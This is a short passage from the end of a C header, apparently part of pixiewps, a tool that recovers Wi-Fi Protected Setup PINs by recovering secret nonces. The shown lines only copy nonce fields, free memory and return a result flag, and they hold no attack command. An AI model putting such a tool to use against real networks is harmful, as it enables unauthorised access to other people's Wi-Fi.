        memcpy(out->e_s1, w->e_s1, PWP_SECRET_NONCE_LEN);
        memcpy(out->e_s2, w->e_s2, PWP_SECRET_NONCE_LEN);
    }

    free(w);
    return out->found;
}

#endif /* PIXIEWPS_ESP_H */
